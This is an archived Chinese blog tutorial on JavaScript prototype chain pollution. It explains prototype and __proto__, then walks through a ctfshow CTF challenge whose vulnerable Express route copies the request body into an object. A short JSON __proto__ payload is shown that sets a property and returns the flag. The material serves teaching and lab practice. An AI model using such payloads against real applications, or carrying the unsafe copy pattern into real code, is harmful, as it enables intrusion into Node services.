---
title: JS原型链污染
author: 1ocker
blog_name: 1ocker的博客
blog_url: https://diaoqi129.github.io/
source_url: https://diaoqi129.github.io/2024/10/12/JS%E5%8E%9F%E5%9E%8B%E9%93%BE%E6%B1%A1%E6%9F%93-1
published_at: '2024-10-12'
archived_at: '2027-01-01'
category: 01-web-security
tags: []
summary: js原型链污染什么是js原型(prototype)要弄清这个问题，就要先弄清什么事类和对象。类和对象是面向对象的编程语言中的几本概念。这里不进行详细阐述，简单的说，类可以实例化成为对象。二者内部都存在属性和方法。 现在来说原型。原型分为显式原型(prototype)和隐式原型(_proto_)。现在假定有一个类Foo和...
license: 版权归原作者所有
content_hash: sha256:6c726c8f179d331bf88494699f9c7c52da4c8da29ef327a334ca8006b82fe881
---

> **原文标题**：JS原型链污染
> **作者 / 博客**：1ocker（[1ocker的博客](https://diaoqi129.github.io/)）
> **原文链接**：<https://diaoqi129.github.io/2024/10/12/JS%E5%8E%9F%E5%9E%8B%E9%93%BE%E6%B1%A1%E6%9F%93-1>
> **发布日期**：2024-10-12 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# js原型链污染

## 什么是js原型(prototype)

要弄清这个问题，就要先弄清什么事类和对象。
类和对象是面向对象的编程语言中的几本概念。这里不进行详细阐述，简单的说，类可以实例化成为对象。二者内部都存在属性和方法。

现在来说原型。原型分为显式原型(prototype)和隐式原型(_*proto_*)。现在假定有一个类Foo和一个Foo类实例化得出的对象foo。我们可以通过

```javascript
Foo.prototype.FunctionName =
```

来定义原型。完成了定义后，就可以通过

```javascript
foo.FunctionName();
```

来对定义好的函数来进行调用了。

而__proto__和prototype的关系为：foo.__proto__ == Foo.prototype

总的来说，prototype是类的一个属性，而由该类实例化得到的对象都会拥有prototype的属性和方法。

## 什么是js原型链

![img1](./images/01.webp)

这张图中可以看到，通过 __proto__ 可以一直往前找对象的原型，就形成了原型链。

而js在寻找属性时，如果在当前的对象中找不到，则会去对象的 __proto__ 中寻找。这个寻找机制就是原型继承链。

## 原型链污染

前文中已经提到，我们可以通过对象的 __proto__ 来访问类的原型。那么如果我门修改一个类的对象的 __proto__ ，是否就可以控制该类的其他对象的属性了呢

```javascript
let foo = {bar : 1};
console.log(foo.bar);
//通过__proto__来修改属性bar的值
foo.__proto__.bar = 2;

let zoo = {};
console.log(zoo.bar);
```

运行这段代码可以发现，虽然zoo为一个空属性，但是输出其bar属性会发现结果为2。这就意味着我们通过一个对象来修改原型链，从而影响了其他的对象的属性。这就是js原型链污染的基本原理。

## 利用条件

### 1.merge/copy函数

merge函数合并两个对象时，对于属性的值时对象或者数组的，merge会把他们的引用复制给目标对象。因此，在merge完成后，修改源对象的属性，目标对象的属性也会发生变化。

这里用ctfshow的题目做例子

```javascript
var express = require('express');
var router = express.Router();
var utils = require('../utils/common');

/* GET home page.  */
router.post('/', require('body-parser').json(),function(req, res, next) {
  res.type('html');
  var flag='flag_here';
  var secert = {};
  var sess = req.session;
  let user = {};
  utils.copy(user,req.body);
  if(secert.ctfshow==='36dboy'){
    res.end(flag);
  }else{
    return res.json({ret_code: 2, ret_msg: '登录失败'+JSON.stringify(user)});
  }

});

module.exports = router;
```

这是题目登陆界面的源码，可以看到，这里把req.body也就是用户的请求内容copy到了user中，进行登陆。但是利用刚才的知识，如果传入一个

```javascript
"__proto__" : {
	"ctfshow":"36dboy"
}
```

就可以做到就该secret的对象的效果，从而得到flag。
